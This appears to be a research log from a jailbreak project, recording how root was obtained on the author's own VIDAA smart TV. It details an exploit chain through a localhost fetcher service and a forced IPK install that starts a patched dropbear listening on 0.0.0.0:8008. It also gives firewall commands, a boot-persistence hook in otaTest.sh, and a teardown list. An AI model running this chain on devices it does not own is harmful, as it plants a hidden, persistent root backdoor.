# 04 — Root achieved: superwatch FaaS chain (2026-12-22)

Session root on the owned 70A6K, same method family as the 55A7KAU
(09.09O) and 50C350LS (09.09M.P1124) chains, with the constants measured
on this unit in [02-recon-ladder.md](02-recon-ladder.md). OTA frozen
beforehand; every write landed on rw partitions (`/APPS`, `/var/local`).

## Chain that worked

```
TV browser page (tools/u7q/web/install-u909.html, served from :9000)
  └─ wss://localhost:9888 start basic/fetcher (service, autoStart:false)
  └─ vowOS.service.syncExecute("basic/fetcher", {api:"fetchFile", …})
       ├─ /APPS/pkgs/tv.vidaa.jsservice.basic/CHA/functions/fetch/sw2.js
       └─ /APPS/installer.ipk            (both "download finished", uid 314)
  └─ POST https://localhost:9888/function/basic/fetch/sw2
       {"list":["90:54:90;re.installer","91:53:91;/APPS/installer.ipk;re.installer;"]}
       └─ replies 90:0 (uninstall) and 91:0 (install) — command ids 53/54
            confirmed empirically on this build (sister P1124 value)
            └─ /usr/local/scripts/ipk_install.sh (bash) → opkg --force-reinstall
                 └─ IPK postinst: Uid 0, CapEff 0000003fffffffff
                      ├─ static ARMv7 dropbear 2022.83 (a7k patches) → 0.0.0.0:8008
                      ├─ iptables -I FIREWALL_IN_EULAON 1 … --dport 8008 ACCEPT
                      └─ /APPS/shell whitelist, host key, pid file
```

- IPK: `tools/u7q/scripts/make_installer.py --arch mtk9602 --shell /bin/sh`
  (791 KB; `Architecture: mtk9602` verified in the control member).
- Dropbear: `tools/u7q/scripts/build_dropbear_a7k.sh` with the Arm 13.2
  `arm-none-linux-gnueabihf` toolchain, stripped (673 KB / 578 KB).
  `fill_passwd` patch (uid 0 → `/APPS/.re_sshd/root_home`, shell `/bin/sh`)
  + `/etc/shells` → `/APPS/shell` literal patch. Key-only
  (`DROPBEAR_SVR_PASSWORD_AUTH 0` — the `-s` flag is rejected, postinst
  fallback worked as designed).
- Key: `server/keys/tv_root_ed25519` (gitignored; private key never left
  the host).

## Live proof (root SSH)

```
$ ssh -p 8008 -i server/keys/tv_root_ed25519 root@192.168.1.63
Uid:    0       0       0       0
Gid:    0       0       0       0
CapEff: 0000003fffffffff
Linux version 4.19.79+ … #1 SMP PREEMPT Mon Nov 24 09:57:43 CST 2025
```

`id` is absent on this build (sister P1124 delta confirmed) — the identity
proof is `/proc/self/status`, a literal uid-0 reading, not the indirect
file-ownership grade the 50C350LS report had to settle for.

## Post-install readings (over root SSH)

- **OTA: `/OAD/AppUpgradeSwitch.json` `upgradeFlag:"0"` for country BRA**
  (server-stamped, md5-checked). EACCES as uid 314 pre-root; readable as
  root. Freeze = menu off + router DNS block + flag already 0.
- **busybox IS present** at `/usr/local/bin/busybox` (delta vs the
  50C350LS "no busybox" note) — not on the dropbear session PATH and no
  applet symlinks; `id`, `wget`, `curl`, `nc` absent. bash 3.2.57 present.
  `iptables`, `opkg`, `ipk-update` in `/usr/local/bin`.
- Firewall: INPUT policy ACCEPT → `FIREWALL_IN_EULAON` (DROP blacklist of
  debug ports incl. 22/23/9222/…); our ACCEPT for 8008 is rule 1.
  `FIREWALL_IN_EULAOFF` exists unreferenced. ALV_BLOCK ad/telemetry chain
  installed by the canonical postinst (15 REJECT rules; reversible).
- `/var/local` was clean before the hook (no `otaTest.sh`, no alvidaa
  state — no other agent session on this TV).
- SSDP descriptor (port **38400**, `/MediaServer/rendererdevicedesc.xml`):
  `transport_protocol=3290`, `region=8` (SA/BRA), `brand=his`,
  `vidaa_support=1`. (MACs present in the descriptor are redacted here.)
- `launcher bridge FAILED` in the postinst log is expected — no alvidaa
  bridge binary on this unit; that step is a no-op. `DEVTCP-FAIL:1`
  (`/dev/tcp/: Is a directory`) is the canonical postinst's placeholder
  probe; harmless.

## Traps hit

- **`scp` (SFTP mode) fails**: no `sftp-server` on the TV
  (`/usr/libexec/sftp-server: No such file or directory`). Ship files with
  `ssh … 'cat > /path' < localfile` (or legacy `scp -O` if a remote scp
  binary exists — unverified here).
- **Canonical `make_installer.py` postinst bug**: the bash-present branch
  is `echo "bash present"      printf '/bin/bash\n' >> /APPS/shell` — no
  separator, so the whitelist got a garbage second line
  (`bash present printf /bin/bash`). Login still worked (`/bin/sh` first
  line + forced shell), but the file was rewritten cleanly over SSH
  (`/bin/sh` + `/bin/bash`). Tool fix belongs in a separate product PR.
- Dropbear session PATH is minimal — export
  `PATH=/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin` (the `server/tv`
  wrapper idiom).

## Boot persistence — the native hook door (armed, cold-boot pending)

Recon ([02](02-recon-ladder.md)) measured `/etc/rc.d/rc.local` executing
`/var/local/otaTest.sh` as root at boot when present. Armed it with a
re-arm hook (deployed over root SSH, `cat > /var/local/otaTest.sh`):

- loop ≤24×10 s: start dropbear if `:1F48` is not LISTEN in
  `/proc/net/tcp`; insert the 8008 ACCEPT once `FIREWALL_IN_EULAON`
  exists (the chain can be created late by a vendor daemon); exit ARMED
  when both hold. Log: `/var/local/alvidaa-hook.log`.
- Live idempotence test: `ARMED at attempt 0` (no restart, no duplicate
  rule).
- No prior hook existed (ENOENT verified) — nothing to back up; the
  rolling-backup discipline applies to any future overwrite.
- **Cold-boot verification pending** (owner-scheduled reboot). Fallback
  if the hook door fails at boot: the `re_sshd` serviceList lane
  (serviceList.json measured present, 4 stock entries).

## State on the TV now (teardown list)

1. `/APPS/pkgs/tv.vidaa.jsservice.basic/CHA/functions/fetch/sw2.js` — delete.
2. `/APPS/installer.ipk` — delete (or keep for manual re-trigger).
3. opkg package `re.installer` + `/APPS/pkgs/APPS/.re_sshd/` leftovers —
   `opkg remove re.installer`, then `rm -rf` leftovers.
4. `/APPS/.re_sshd/` (binaries, keys, logs) — `rm -rf`.
5. `/APPS/shell` — delete.
6. `/var/local/otaTest.sh` + `/var/local/alvidaa-hook.log` — delete
   (persistence teardown).
7. Firewall: `iptables -D FIREWALL_IN_EULAON 1` (the 8008 ACCEPT);
   ALV_BLOCK chain: `iptables -D OUTPUT -j ALV_BLOCK; iptables -F ALV_BLOCK;
   iptables -X ALV_BLOCK`.
8. Recon markers ([03](03-write-surface.md)) — `rm` the four dot-files.
9. A reboot clears the volatile firewall state and stops dropbear; with
   the hook removed, root access is gone until re-triggered.

No read-only partition was modified; verified boot stays green.